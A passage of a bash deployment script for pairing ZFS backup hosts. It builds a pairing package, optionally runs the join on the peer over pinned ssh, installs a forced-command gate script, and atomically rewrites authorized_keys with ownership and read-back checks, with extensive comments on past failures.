        if zfs list -H -o name "$dest_root" >/dev/null 2>&1; then
            log "target dataset $dest_root already exists"
        else
            zfs create -p "$dest_root" && log "created target dataset $dest_root" \
                || die "zfs create -p $dest_root failed"
        fi
        # The mirror image of what --join does on the peer, and it was simply
        # missing: --join delegates the SOURCE side over there, but nothing
        # delegated the RECEIVE side over here. As root that is invisible -- the
        # pairing looks finished and the first delegated snapget.sh run dies on
        # 'cannot receive: permission denied'. zfs allow is inherited by
        # descendants, so one grant on the per-peer root covers every dataset
        # received under it, whatever the peer decides to send.
        if [ -n "$PEER_LOCAL_USER" ]; then
            zfs allow -u "$PEER_LOCAL_USER" "$ZFS_PERMS" "$dest_root" \
                || die "zfs allow failed for $dest_root"
            log "delegated ($ZFS_PERMS) on $dest_root to $PEER_LOCAL_USER"
        else
            log "no --local-user given -- $dest_root is delegated to nobody, the generated jobs will have to run as root"
        fi
    fi

    local my_label; my_label=$(hostname -s 2>/dev/null || hostname)
    local proposed_account="zfsbackup-${my_label}"
    [ "$PEER_AS" = "root" ] && proposed_account="root"

    local pub; pub=$(cat "${active_keyfile}.pub")
    local rotating="no" prev_pub=""
    if [ "$PEER_ROTATE" -eq 1 ]; then
        rotating="yes"
        prev_pub=$(cat "${keyfile}.pub" 2>/dev/null || echo "")
    fi
    cat > "$mpath" <<EOF
# peer pairing manifest (initiator side) -- managed by deploy.sh --pair, do not edit by hand
PEER_SAVED_ROLE=$PEER_ROLE
PEER_SAVED_DATASETS="$PEER_DATASETS"
PEER_SAVED_REQUESTED="$PEER_REQUESTED"
PEER_SAVED_TARGET=$PEER_TARGET
PEER_SAVED_AS=$PEER_AS
PEER_SAVED_MODE=$PEER_MODE
PEER_SAVED_ACCOUNT=$proposed_account
PEER_SAVED_PORT=$PEER_PORT
PEER_SAVED_BANDWIDTH=$PEER_BANDWIDTH
PEER_SAVED_LOCAL_USER=$PEER_LOCAL_USER
PEER_ROTATING=$rotating
PEER_CURRENT_PUBKEY='$pub'
PEER_PREVIOUS_PUBKEY='$prev_pub'
EOF
    chmod 0600 "$mpath"

    local workdir; workdir=$(mktemp -d)
    cp "${active_keyfile}.pub" "$workdir/pubkey.pub"
    cat > "$workdir/peer.conf" <<EOF
# wsad parowania -- wygenerowane przez deploy.sh --pair, konsumowane przez --join
PEER_CONF_ROLE=$PEER_ROLE
PEER_CONF_DATASETS="$PEER_DATASETS"
PEER_CONF_TARGET=$PEER_TARGET
PEER_CONF_AS=$PEER_AS
PEER_CONF_MODE=$PEER_MODE
PEER_CONF_ACCOUNT=$proposed_account
PEER_CONF_PORT=$PEER_PORT
PEER_CONF_INITIATOR_LABEL=$my_label
EOF
    # Written only when there is an identity. COMPATIBILITY: a --join older
    # than this key refuses it as unknown (loudly, nothing changed) -- the
    # source updates through the same hourly pull as the collector.
    local _my_id; _my_id=$(collector_identity)
    [ -n "$_my_id" ] && echo "PEER_CONF_INITIATOR_ID=$_my_id" >> "$workdir/peer.conf"
    # Only ever written when there IS a request to carry. An absent key reads
    # exactly like every package produced before this change, so an older
    # collector's wsad still joins and still gets the whole-estate draft it
    # always got -- the narrowing is opt-in by presence, never a new required
    # field that would refuse a package from a host that has not updated yet.
    [ -n "$PEER_REQUESTED" ] && echo "PEER_CONF_REQUESTED=\"$PEER_REQUESTED\"" >> "$workdir/peer.conf"
    # REV-20260802-033 slice 9 / U10 condition 3: the peer's OWN manifest
    # records that this entry was created remotely -- do_join reads this flag
    # from the validated package and writes it, plus who/when on ITS side,
    # into its own manifest. Not written unless the flag was actually given.
    [ "$PEER_JOIN_REMOTELY" -eq 1 ] && echo "PEER_CONF_REMOTE_JOIN=yes" >> "$workdir/peer.conf"
    local outdir="/root/scripts/pairing"
    mkdir -p "$outdir"
    local suffix=""; [ "$PEER_ROTATE" -eq 1 ] && suffix="-rotate"
    local pkg="$outdir/${my_label}-to-${label}${suffix}.tgz"
    tar -C "$workdir" -czf "$pkg" peer.conf pubkey.pub
    rm -rf "$workdir"

    # REV-20260802-033 slice 9 / U10: opt-in remote --join + scope editor.
    # Three conditions from the discussion, all held to exactly:
    #   1. Finalize (--commit-scope, the GRANT) stays local, always -- this
    #      block never runs it, over ssh -t or otherwise. Only --join (which
    #      grants nothing since U2) and the SCOPE EDITOR (an interactive
    #      session, not an automated commit) are automated.
    #   2. Rides the pin ssh-keyscan just established above (/root/.ssh/
    #      known_hosts) -- no accept-new, no separate trust decision.
    #   3. The peer's manifest records the remote origin (PEER_CONF_REMOTE_JOIN
    #      above, consumed by do_join below).
    # On any failure this WARNS and falls through to the manual instructions
    # -- "manual transfer remains as the emergency path" (U10) means exactly
    # that a failed automated attempt must not strand the operator.
    # REV-20260804-037 F1: the old remote command joined draft and editor with
    # a bare ';' (editor opened even after a failed draft) and discarded the
    # draft's stderr (2>/dev/null) -- the one diagnostic that explains why. A
    # failed draft plus an editor opened as root on a NONEXISTENT path can
    # itself create an empty/partial scope file, which then blocks a clean
    # re-draft (the generator refuses to overwrite an existing file). Worse,
    # $remote_ok was set right after --join and never revisited, so a failed
    # editor only warned while the final summary still called the scope
    # "edited" -- true state was join_ok, not join_ok-and-scope_ok.
    #
    # Fixed by staging the four substeps explicitly (draft only if the scope
    # is absent; stop before the editor if the draft failed; run the editor;
    # then the NON-GRANTING --commit-scope-check as proof the file the editor
    # produced actually parses) and reporting via distinct exit codes, so the
    # final summary can name the exact stage reached instead of collapsing
    # everything but a scp/ssh transport failure into one bucket.
    local remote_ok=0 scope_rc=-1
    local remote_scope; remote_scope=$(peer_scope_path "$my_label")
    # 0 or 1, never anything else: this value is pasted into a remote command.
    local by_collector=0; [ "${JOIN_SCOPE_BY_COLLECTOR:-0}" = 1 ] && by_collector=1
    if [ "$PEER_JOIN_REMOTELY" -eq 1 ]; then
        log "--join-remotely: delivering the bundle and running --join on $PEER_HOST over the pin just established..."
        # BOUNDED, and stdin CLOSED. `--join` asks for scope acceptance and
        # deliberately has no --yes; run from here it has no terminal, so the
        # question can never be answered. Measured on site-a 2026-08-20:
        # the peer sat in `wchan=pipe_read stdin=pipe:` for over six minutes,
        # silent, and would have sat there forever.
        #
        # The sting was that this branch ALREADY handles a failed join -- the
        # else arm below prints the manual steps and the caller carries on.
        # That recovery simply could not be reached, because the call never
        # returned. A design that survives failure is defeated by a call that
        # cannot fail.
        #
        # `ssh -n` is the fix that matters: the remote read gets EOF at once
        # and --join exits with its own "join interrupted before scope
        # acceptance", which is precisely the failure the else arm was written
        # for. Confirmed live before this change by running the same path with
        # stdin closed by hand -- the fallback fired exactly as designed.
        #
        # `timeout` is the second bound, for a stall that is NOT about stdin (a
        # wedged link, a peer paging). Its own absence is safe rather than
        # clever: no `timeout` binary means the command fails, which lands in
        # the same else arm instead of hanging. coreutils is already a hard
        # dependency here (md5sum), so this is not a new one in practice.
        if timeout "$PEER_REMOTE_JOIN_TIMEOUT" \
               scp -o UserKnownHostsFile=/root/.ssh/known_hosts -o StrictHostKeyChecking=yes \
               -P "$PEER_PORT" "$pkg" "root@$PEER_HOST:/root/" \
           && timeout "$PEER_REMOTE_JOIN_TIMEOUT" \
               ssh -n -o UserKnownHostsFile=/root/.ssh/known_hosts -o StrictHostKeyChecking=yes \
                  -p "$PEER_PORT" "root@$PEER_HOST" \
                  "cd $REPO_DIR && DEPLOY_PHASES_QUIET=${DEPLOY_PHASES_QUIET:-0} JOIN_SCOPE_BY_COLLECTOR=$by_collector ./deploy.sh --join=/root/$(basename "$pkg")"; then
            remote_ok=1
            log "remote --join on $PEER_HOST succeeded."
            if [ -n "$PEER_MODE" ] && [ "$by_collector" -eq 1 ]; then
                # Same promise as in guided_join_scope: the collector writes
                # the scope next, so a draft here is a document nobody will
                # read, and P6's "nothing was granted -- finish it THERE" would
                # be false a moment later.
                scope_rc=6
                log "the scope on $PEER_HOST is written and committed by the collector's --grant-remotely next -- no draft, no editor here"
            elif [ -n "$PEER_MODE" ]; then
                if have_terminal; then
                    log "opening the scope editor on $PEER_HOST over ssh -t (drafts it first only if it does not exist yet, same as 'crontab -e')..."
                else
                    log "no terminal here, so the scope will be DRAFTED on $PEER_HOST but not opened -- the commands to review it come below (P6)"
                fi
                remote_scope_stage "$my_label" "$PEER_HOST" "$PEER_PORT" "$remote_scope"
                scope_rc=$?
                [ "$scope_rc" -ne 0 ] && warn "the remote scope stage on $PEER_HOST did not finish cleanly (see above) -- see the exact recovery step below"
            fi
        else
            # 124 is timeout(1)'s "I killed it". Name that case separately: a
            # peer that stalled is a different problem from a peer that
            # refused, and collapsing them sends the operator looking for an
            # ssh error message that was never printed.
            if [ "$?" -eq 124 ]; then
                warn "--join-remotely gave up after ${PEER_REMOTE_JOIN_TIMEOUT}s -- the peer accepted the connection but the remote step did not finish. Nothing here is half-done: --join commits nothing before scope acceptance. Falling back to the manual steps below."
            else
                warn "--join-remotely could not complete automatically (see any ssh/scp error above) -- falling back to the manual steps below."
            fi
        fi
    fi

    echo
    log "===================================================================="
    if [ "$remote_ok" -eq 1 ]; then
        log "Package delivered and --join run remotely on $PEER_HOST (--join-remotely)."
        if [ -n "$PEER_MODE" ]; then
            case "$scope_rc" in
                0)
                    log "Scope edited remotely and verified (--commit-scope-check OK, ssh -t)."
                    log "Remaining: run THERE, locally on $PEER_HOST:"
                    log "  ssh root@$PEER_HOST"
                    log "  cd $REPO_DIR && ./deploy.sh --commit-scope=$my_label"
                    ;;
                2)
                    log "The draft FAILED (see the error above) -- no scope file was created."
                    log "The join is already done, do NOT repeat it. Manually on $PEER_HOST:"
                    log "  ssh root@$PEER_HOST"
                    log "  cd $REPO_DIR"
                    log "  ./deploy.sh --draft-scope=$my_label"
                    log "  \${EDITOR:-vi} $remote_scope"
                    log "  ./deploy.sh --commit-scope-check=$my_label"
                    ;;
                3)
                    log "The editor session on $PEER_HOST exited non-zero -- the scope is NOT ready."
                    log "The file may already exist (if the draft succeeded): $remote_scope"
                    log "Manually on $PEER_HOST:"
                    log "  ssh root@$PEER_HOST"
                    log "  cd $REPO_DIR"
                    log "  \${EDITOR:-vi} $remote_scope"
                    log "  ./deploy.sh --commit-scope-check=$my_label"
                    ;;
                4)
                    log "The scope was edited but did NOT pass --commit-scope-check (see the error above)."
                    log "Fix it manually on $PEER_HOST:"
                    log "  ssh root@$PEER_HOST"
                    log "  cd $REPO_DIR"
                    log "  \${EDITOR:-vi} $remote_scope"
                    log "  ./deploy.sh --commit-scope-check=$my_label"
                    ;;
                6)
                    log "Scope: the collector will write and commit it right after this step (--grant-remotely), exactly as requested. Nothing to do on $PEER_HOST."
                    ;;
                5)
                    # P6. Not a failure -- a refusal to fake consent. The draft
                    # exists and is the whole point; what is missing is a human,
                    # and no exit code can supply one.
                    log "The scope was DRAFTED on $PEER_HOST but NOT edited -- this run has no terminal."
                    log "The scope is a consent document. An editor opened in front of nobody creates no consent, so we do not open it."
                    log "Nothing was granted. Finish THERE, on $PEER_HOST:"
                    log "  ssh root@$PEER_HOST"
                    log "  cd $REPO_DIR"
                    log "  \${EDITOR:-vi} $remote_scope   # narrow it to what you really hand over"
                    log "  ./deploy.sh --commit-scope=$my_label"
                    ;;
                *)
                    log "Remaining: run THERE, locally on $PEER_HOST:"
                    log "  ssh root@$PEER_HOST"
                    log "  cd $REPO_DIR"
                    log "  ./deploy.sh --draft-scope=$my_label   # if it does not exist yet"
                    log "  \${EDITOR:-vi} $remote_scope"
                    log "  ./deploy.sh --commit-scope-check=$my_label"
                    ;;
            esac
            log "(finalization/grant NEVER travels remotely -- U10, condition 1)"
        fi
    else
        log "Package ready: $pkg"
        log "Move it to $PEER_HOST manually and run it there from the console:"
        log "  scp $pkg root@$PEER_HOST:/root/"
        log "  ssh root@$PEER_HOST"
        log "  cd $REPO_DIR && ./deploy.sh --join=/root/$(basename "$pkg")"
    fi
    if [ "$PEER_ROTATE" -eq 1 ]; then
        log "After --join there: verify with a dry run using the NEW key ($active_keyfile -n),"
        log "only then here: --pair --peer=$PEER_HOST --revoke-old"
    fi
    log "===================================================================="
}

# ------------------------------------------------------------------------------
# The peer-side gate (ADR-0012 DISABLED). Installed here, at --join, because
# this is the one moment the relationship's account and key are both being
# created: a gate installed later would leave a window in which the key runs
# ungated, and a gate installed by hand would be one more thing to forget.
#
# Deployed OUTSIDE the repo checkout, same reasoning as update-control.sh: a
# rollback of the managed checkout must not be able to remove the thing that
# enforces a disable. If the gate file ever goes missing, sshd runs a command
# that does not exist and the relationship fails loudly -- fail-closed, which
# is the correct direction for this particular file.
PAIR_GATE_PATH="${PAIR_GATE_PATH:-/usr/local/sbin/zfs-pair-gate}"
# PAIR_GATE_STATE_DIR is declared far above, next to ALERT_SHARED_DIR: Phase 4's
# group sweep has to know which subtree to leave alone, and it runs long before
# this section. Kept as one definition rather than two literals -- the whole
# point is that the sweep and the gate agree on the same path.

# pair_label_valid <label>
#
# The ONE grammar for a relationship label on the installing side, applied
# before any path is built or any forced-command line is rendered. Rejects
# the empty string, the path components '.' and '..' (REV-20260806-051 F1 --
# they pass a character-class check and then resolve to real directories),
# and anything outside the project's usual name charset, which also excludes
# '/'. Deliberately mirrored, not shared, with the copy inside
# zfs-pair-gate.sh: that file is deployed standalone and must not depend on
# sourcing this one.
pair_label_valid() {
    case "${1-}" in
        ""|.|..) return 1 ;;
        *[!A-Za-z0-9._-]*) return 1 ;;
        *) return 0 ;;
    esac
}

# gate_state_dir_ok "<mode> <group>" <account>
#
# Does the relationship's state directory actually let its account remove the
# marker? Two conditions, and the GROUP DIGIT is the whole point of the second
# one: `stat -c %a` renders 0755 as "755", and a pattern looking for a 7
# anywhere in that string matches the OWNER's digit while the group cannot
# write at all (REV-20260806-050 F1 -- exactly the degraded state this check
# was added to catch, accepted for the wrong reason). Modes may be three or
# four digits (2775), so the group digit is the second from the right, never
# a fixed offset from the left.
#
# Split out as its own function purely so it can be tested by value instead of
# by stubbing a filesystem.
gate_state_dir_ok() {
    local st="$1" account="$2" mode grp
    [ -n "$st" ] || return 1                 # stat failed
    case "$st" in *" "*) ;; *) return 1 ;; esac
    mode="${st%% *}"; grp="${st##* }"
    [ "$grp" = "$account" ] || return 1
    case "$mode" in ""|*[!0-7]*) return 1 ;; esac
    [ "${#mode}" -ge 2 ] || return 1
    case "${mode:$(( ${#mode} - 2 )):1}" in
        2|3|6|7) return 0 ;;
    esac
    return 1
}

# install_pair_gate <label> <account>
install_pair_gate() {
    local label="$1" account="$2"
    pair_label_valid "$label" || {
        warn "refusing to install a gate for '$label': not a valid relationship label"
        return 1
    }
    # $_DEPLOY_DIR, not $REPO_DIR: the gate must come from the checkout this
    # very script was invoked from (BASH_SOURCE, never $0 -- see the crontab
    # incident this project already had), not from wherever REPO_DIR happens
    # to point on a host where the two differ.
    local src="$_DEPLOY_DIR/zfs-pair-gate.sh"
    [ -r "$src" ] || { warn "$src is missing from this checkout"; return 1; }

    if [ -L "$PAIR_GATE_PATH" ]; then
        warn "$PAIR_GATE_PATH is a symlink -- refusing to install through it"
        return 1
    fi
    install -m 0755 -o root -g root "$src" "$PAIR_GATE_PATH" \
        || { warn "could not install $src to $PAIR_GATE_PATH"; return 1; }
    # Read back by RUNNING it, not by stat'ing it: an installed file that
    # cannot execute (noexec mount, wrong interpreter) would otherwise be
    # discovered by the first backup instead of by this install.
    "$PAIR_GATE_PATH" -V >/dev/null 2>&1 \
        || { warn "$PAIR_GATE_PATH was written but does not run"; return 1; }

    # The relationship's own state directory. Group-owned by the account and
    # group-writable, because the owner's model (2026-08-06) lets the
    # relationship's key run `enable` -- the removal of the marker is an
    # unlink IN this directory. The PARENT stays root-owned and not group
    # writable, so no relationship can reach another's state.
    mkdir -p "$PAIR_GATE_STATE_DIR" || { warn "could not create $PAIR_GATE_STATE_DIR"; return 1; }
    chmod 0755 "$PAIR_GATE_STATE_DIR" 2>/dev/null || :
    mkdir -p "$PAIR_GATE_STATE_DIR/$label" || { warn "could not create $PAIR_GATE_STATE_DIR/$label"; return 1; }
    if [ "$account" != root ]; then
        chown "root:$account" "$PAIR_GATE_STATE_DIR/$label" 2>/dev/null || :
        chmod 0775 "$PAIR_GATE_STATE_DIR/$label" 2>/dev/null || :
        # VERIFY, do not assume. Seen live on site-a pve2 (2026-08-06) and
        # again on pve9 (2026-08-20): the chown did not take, the directory
        # kept the group it inherited from the parent's setgid bit, and
        # because this only warned the relationship came out of enrolment
        # looking complete. The operator discovers it at the worst possible
        # moment -- while trying to engage a block.
        #
        # WHICH verb breaks was stated backwards here until 2026-08-20, and
        # the error mattered because the warn-but-continue decision rested on
        # it. Measured, not reasoned: `disable-client` is what fails. Both
        # verbs write to this DIRECTORY -- disable creates the marker, enable
        # unlinks it -- so a directory the account cannot write costs the
        # whole gate, not just the lift. The live failure reads:
        #     zfs-pair-gate: .../relationships/<label>/disabled.new:
        #     Permission denied
        # Kept non-fatal to the join, now for a reason that survives the
        # correction: the account and key exist by this point, the join is
        # otherwise sound, and root on the peer can repair it in two commands
        # without redoing enrolment. What is lost until then is the hard pause
        # in BOTH directions, so that is what the message has to say.
        local st; st=$(stat -c '%a %G' "$PAIR_GATE_STATE_DIR/$label" 2>/dev/null) || st=""
        if ! gate_state_dir_ok "$st" "$account"; then
            warn "$PAIR_GATE_STATE_DIR/$label is not group-writable by '$account' (now: $(stat -c '%a %U:%G' "$PAIR_GATE_STATE_DIR/$label" 2>/dev/null))"
            warn "  consequence: the hard pause is UNUSABLE for this relationship -- 'disable-client' cannot write the marker and 'enable-client' cannot remove it. The gate still refuses whatever is ALREADY marked disabled; what you cannot do is engage or lift a block without root here."
            warn "  fix here, then re-run --join (it is a safe no-op reconfirmation):"
            warn "    chown root:$account $PAIR_GATE_STATE_DIR/$label && chmod 0775 $PAIR_GATE_STATE_DIR/$label"
        fi
    else
        chmod 0755 "$PAIR_GATE_STATE_DIR/$label" 2>/dev/null || :
    fi
    log "pair gate installed at $PAIR_GATE_PATH; relationship state at $PAIR_GATE_STATE_DIR/$label"
    return 0
}

# refresh_pair_gate -> 0 current, refreshed or absent | 1 could not refresh
#
# The gate is a COPY outside the checkout and only --join wrote it, while the
# hourly self-update runs a bare deploy.sh. So a fixed gate reached a host only
# when someone re-ran --join by hand. Measured 2026-10-15: #547's scope fix
# sat in the checkout on every lab host while the installed gate still dropped
# a multi-dataset scope, until it was copied by hand; site-a pve1/pve2
# kept the old one. Owner decision the same evening: the update refreshes it.
#
# REFRESH, NEVER CREATE. No gate on the host means no relationship was ever
# joined here, and putting one in place would be a new trust surface, not an
# update.
#
# Written NEXT TO the live file, run with -V, and only then renamed over it:
# sshd starts the gate on every connection, the rename is atomic, and a new
# gate that does not run leaves the old one where it was.
refresh_pair_gate() {
    local src="$_DEPLOY_DIR/zfs-pair-gate.sh" tmp
    if [ -L "$PAIR_GATE_PATH" ]; then
        warn "$PAIR_GATE_PATH is a symlink -- refusing to refresh the pair gate through it"
        return 1
    fi
    if [ ! -e "$PAIR_GATE_PATH" ]; then
        log "no pair gate at $PAIR_GATE_PATH (no relationship joined here) -- nothing to refresh"
        return 0
    fi
    [ -r "$src" ] || { warn "$src is missing from this checkout -- the pair gate at $PAIR_GATE_PATH was NOT refreshed"; return 1; }
    if cmp -s "$src" "$PAIR_GATE_PATH"; then
        log "pair gate at $PAIR_GATE_PATH matches this checkout"
        return 0
    fi
    if [ "$CHECK_ONLY" -eq 1 ]; then
        warn "pair gate at $PAIR_GATE_PATH differs from this checkout -- a plain run replaces it"
        return 0
    fi
    tmp="$PAIR_GATE_PATH.new.$$"
    if ! install -m 0755 -o root -g root "$src" "$tmp"; then
        rm -f "$tmp"
        warn "could not write $tmp -- the pair gate at $PAIR_GATE_PATH was NOT refreshed"
        return 1
    fi
    if ! "$tmp" -V >/dev/null 2>&1; then
        rm -f "$tmp"
        warn "the new pair gate does not run -- the old one stays at $PAIR_GATE_PATH"
        return 1
    fi
    if ! mv -f "$tmp" "$PAIR_GATE_PATH"; then
        rm -f "$tmp"
        warn "could not move the new pair gate over $PAIR_GATE_PATH -- the old one stays"
        return 1
    fi
    log "pair gate at $PAIR_GATE_PATH refreshed from this checkout"
    return 0
}

# write_gated_key_line <authorized_keys> <pubkey line> <label>
#
# Replaces THIS relationship's line and nothing else. Not append-only any
# more: the line now carries a forced command, so a stale bare copy of the
# same key sitting above it would authenticate ungated and silently defeat
# every disable. Every OTHER line in the file is preserved byte for byte --
# other relationships, other tools, and the operator's own keys.
#
# Written to a temp file in the same directory and renamed, so a crash cannot
# leave a truncated authorized_keys (which locks the account out entirely),
# and read back before the rename is trusted.
write_gated_key_line() {
    local ak="$1" pub="$2" label="$3"
    # Before anything is written: a forced-command line carrying '.' or '..'
    # would be a gate that cannot identify itself (REV-20260806-051 F1).
    pair_label_valid "$label" || {
        warn "refusing to render a key line for '$label': not a valid relationship label"
        return 1
    }
    # The key material only: type + base64, without any comment. That is what
    # identifies "the same key" across a re-join whose comment changed.
    # Validated as a KEY, not merely as "two words": the first field must be a
    # real key type, which also means an authorized_keys options prefix
    # (command="...", environment="...") can never arrive here and be pasted
    # in as if it were key material -- defence in depth beside the check the
    # package parser already does on pubkey.pub.
    local ktype kdata
    ktype=$(printf '%s' "$pub" | awk '{print $1}')
    kdata=$(printf '%s' "$pub" | awk '{print $2}')
    case "$ktype" in
        ssh-*|ecdsa-*|sk-ssh-*|sk-ecdsa-*) ;;
        *) warn "not a public key: '$ktype' is not a key type"; return 1 ;;
    esac
    [ -n "$kdata" ] || { warn "not a public key: no key material after the type"; return 1; }
    local keymat="$ktype $kdata"

    local want="command=\"$PAIR_GATE_PATH $label\",restrict $pub"
    local tmp="$ak.new.$$"

    # Everything that is not this key, verbatim. `grep -vF` on the key
    # material catches both the bare form and any previously gated form.
    if [ -s "$ak" ]; then
        grep -vF "$keymat" "$ak" > "$tmp" 2>/dev/null || : # no match => empty file, fine
    else
        : > "$tmp"
    fi
    printf '%s\n' "$want" >> "$tmp" || { rm -f "$tmp"; warn "could not write $tmp"; return 1; }
    chmod 600 "$tmp" 2>/dev/null || :

    # Carry the ORIGINAL file's ownership onto the replacement. An atomic
    # replace done as root otherwise silently hands the account's
    # authorized_keys to root:root, and sshd with StrictModes=yes (the
    # default) then refuses EVERY key in it -- the account is locked out of
    # its own host, including by keys that have nothing to do with this
    # relationship.
    #
    # Found live on site-a pve2, 2026-08-06, by the residue/lockout check
    # for this step: after a clean, correct rewrite, both the relationship key
    # AND the operator's own key stopped working, and auth.log said only
    # "Connection closed [preauth]". do_join happens to repair this a few
    # lines later with its own `chown -R`, so the join path was never broken
    # -- but any other caller (starting with the migration of relationships
    # enrolled before the gate existed) would have locked the account out.
    # A function that replaces a file atomically owns the job of preserving
    # its metadata; relying on an unrelated later chown is how this stays
    # broken for the next caller.
    # REV-20260806-049 F1: this is FAIL-CLOSED, not best-effort. Warning and
    # committing anyway would leave exactly the lockout that motivated the
    # ownership work in the first place -- a root:root authorized_keys that
    # sshd refuses wholesale, taking unrelated operator keys down with it.
    # An atomic writer owns the metadata invariant: if safe ownership cannot
    # be established, the live file is not replaced at all. A relationship
    # that is not gated yet is a known, recoverable state; an account locked
    # out of its own host is not.
    local owner=""
    if [ -e "$ak" ]; then
        owner=$(stat -c '%U:%G' "$ak" 2>/dev/null) || owner=""
    else
        owner=$(stat -c '%U:%G' "$(dirname "$ak")" 2>/dev/null) || owner=""
    fi
    case "$owner" in
        ""|:*|*:) rm -f "$tmp"
                  warn "could not determine who owns $ak (got '$owner') -- refusing to replace it, because a replacement of unknown ownership can lock this account out of its own host. $ak is unchanged."
                  return 1 ;;
    esac
    # Only chown when it is actually needed. Two real cases where the
    # replacement already has the right ownership and a chown would be
    # pointless -- and, worse, could FAIL and block a correct write: this
    # function running as the account itself rather than as root, and any
    # environment whose chown cannot name the same owner back (the dev box
    # this suite also runs on). Compare first, act only on a difference.
    local tmp_owner; tmp_owner=$(stat -c '%U:%G' "$tmp" 2>/dev/null) || tmp_owner=""
    if [ "$tmp_owner" != "$owner" ]; then
        if ! chown "$owner" "$tmp" 2>/dev/null; then
            rm -f "$tmp"
            warn "could not set ownership '$owner' on the replacement -- refusing to commit it. $ak is unchanged; fix the ownership problem and re-run."
            return 1
        fi
    fi

    # Read back BEFORE trusting the rename: the gated line must be present
    # exactly once, and every line that was there before and is not this key
    # must still be there.
    if [ "$(grep -cxF "$want" "$tmp")" != "1" ]; then
        rm -f "$tmp"; warn "read-back failed: the gated key line is not in $tmp exactly once"; return 1
    fi
    local lost=0 line
    if [ -s "$ak" ]; then
        while IFS= read -r line; do
            case "$line" in *"$keymat"*) continue ;; esac
            grep -qxF "$line" "$tmp" || lost=1
        done < "$ak"
    fi
    if [ "$lost" -ne 0 ]; then
        rm -f "$tmp"; warn "read-back failed: another key line would have been lost -- $ak is unchanged"; return 1
    fi

    mv -f "$tmp" "$ak" || { rm -f "$tmp"; warn "could not commit $ak"; return 1; }
    log "installed the gated key line in $ak (forced command: $PAIR_GATE_PATH $label); every other line preserved"
    return 0
}

# verify_join_manifest <path> <role> <as> <mode> <target> <account> <fp> <remote>
# -- REV-20260804-038: reads back a join manifest at <path> and confirms every
# field do_join() rendered actually landed, byte for byte, as parsed values --
# not just "the write returned 0". Explicit parameters (not the caller's own
# locals via bash's dynamic scoping) so this is independently testable, same
# reasoning as remote_scope_stage's own extraction (REV-20260804-037 F1).
# Used twice by do_join(): once on the temp file, before it is trusted enough
# to become the durable record, and again on the final path, after the atomic
# rename -- two different failure classes (a bad render; a rename that landed
# something else) share nothing except that both must be caught before
# "Join zakonczony" is allowed to print.
verify_join_manifest() {
    local path="$1" want_role="$2" want_as="$3" want_mode="$4" want_target="$5" \
          want_account="$6" want_fp="$7" want_remote="$8" want_uid="${9:-}"
    [ -r "$path" ] || return 1
    local got_role got_as got_mode got_target got_account got_fp got_remote got_uid
    { read -r got_role; read -r got_as; read -r got_mode; read -r got_target; \
      read -r got_account; read -r got_fp; read -r got_remote; read -r got_uid; } < <(
        (
            PEER_JOIN_ROLE="" PEER_JOIN_AS="" PEER_JOIN_MODE="" PEER_JOIN_TARGET="" \
            PEER_JOIN_ACCOUNT="" PEER_JOIN_FINGERPRINT="" PEER_JOIN_REMOTE="" \
            PEER_JOIN_ACCOUNT_UID=""
            record_load manifest "$path" 2>/dev/null
            printf '%s\n%s\n%s\n%s\n%s\n%s\n%s\n%s\n' \
                "$PEER_JOIN_ROLE" "$PEER_JOIN_AS" "$PEER_JOIN_MODE" "$PEER_JOIN_TARGET" \
                "$PEER_JOIN_ACCOUNT" "$PEER_JOIN_FINGERPRINT" "$PEER_JOIN_REMOTE" \
                "$PEER_JOIN_ACCOUNT_UID"
        )
    )
    [ "$got_role" = "$want_role" ] && [ "$got_as" = "$want_as" ] \
        && [ "$got_mode" = "$want_mode" ] && [ "$got_target" = "$want_target" ] \
        && [ "$got_account" = "$want_account" ] && [ "$got_fp" = "$want_fp" ] \
        && [ "$got_remote" = "$want_remote" ] && [ "$got_uid" = "$want_uid" ]
}

# do_join -- runs on the second host, once, from its own console. Consumes the
# wsad produced by --pair: never touches any account/relationship other than
# the one this specific package describes.
do_join() {
    # The package was validated and unpacked by prepare_package BEFORE the
    # deployment phases ran -- see the preflight next to --join-check. Nothing
    # is re-read or re-parsed here: a second independent parse of the same path
    # is exactly the window prepare_package's private copy exists to close.
    [ -n "${JOIN_WORKDIR:-}" ] && [ -f "$JOIN_WORKDIR/pubkey.pub" ]         || die "internal: do_join reached without a validated package"
    local workdir="$JOIN_WORKDIR"

    # Local aliases, now that every value has been checked. Named as before so
    # the rest of this function reads unchanged.
    local PEER_CONF_ROLE="${PC[PEER_CONF_ROLE]}"
    local PEER_CONF_TARGET="${PC[PEER_CONF_TARGET]:-}"
    local PEER_CONF_ACCOUNT="${PC[PEER_CONF_ACCOUNT]}"
    local PEER_CONF_AS="${PC[PEER_CONF_AS]}"
    local PEER_CONF_DATASETS="${PC[PEER_CONF_DATASETS]:-}"
    local PEER_CONF_REQUESTED="${PC[PEER_CONF_REQUESTED]:-}"
    local PEER_CONF_MODE="${PC[PEER_CONF_MODE]:-}"
    local PEER_CONF_INITIATOR_LABEL="${PC[PEER_CONF_INITIATOR_LABEL]}"
    local PEER_CONF_REMOTE_JOIN="${PC[PEER_CONF_REMOTE_JOIN]:-}"
    local PEER_CONF_INITIATOR_ID="${PC[PEER_CONF_INITIATOR_ID]:-}"

    # pc_is_label already refused anything this would have had to rewrite, so
    # the old sanitising tr is gone: a label that needed sanitising is now a
    # package to reject, not one to quietly repair.
    local label="$PEER_CONF_INITIATOR_LABEL"
    local mpath; mpath=$(peer_manifest_path "$label")
    local new_fp; new_fp=$(pubkey_fingerprint "$workdir/pubkey.pub")
    local new_pub; new_pub=$(cat "$workdir/pubkey.pub")
    log "package accepted: role=$PEER_CONF_ROLE as=$PEER_CONF_AS account=$PEER_CONF_ACCOUNT from '$label'"
    # ---- validation complete; persistent changes start here ----
    mkdir -p "$PEER_STATE_DIR"

    # ---- collision detection: manifest already exists under this label with
    # a DIFFERENT account/target -- that is two unrelated peers colliding on
    # the same label, not a rotation. Refuse rather than guess. A matching
    # account/target with a different key is treated as a legitimate rotation
    # driven by --rotate on the other side. ----
    local prior_granted_datasets="" prior_id=""
    if [ -r "$mpath" ]; then
        PEER_JOIN_INITIATOR_ID=""
        record_load manifest "$mpath"
        prior_id="${PEER_JOIN_INITIATOR_ID:-}"
        # ONE LABEL, ONE MACHINE. A different identity under a known label is a
        # second collector with the same short hostname, not a rotation: refused
        # before any account, key or grant is touched. A manifest from before
        # the identity existed takes the first one it is shown.
        if [ -n "$prior_id" ]; then
            [ -n "$PEER_CONF_INITIATOR_ID" ] \
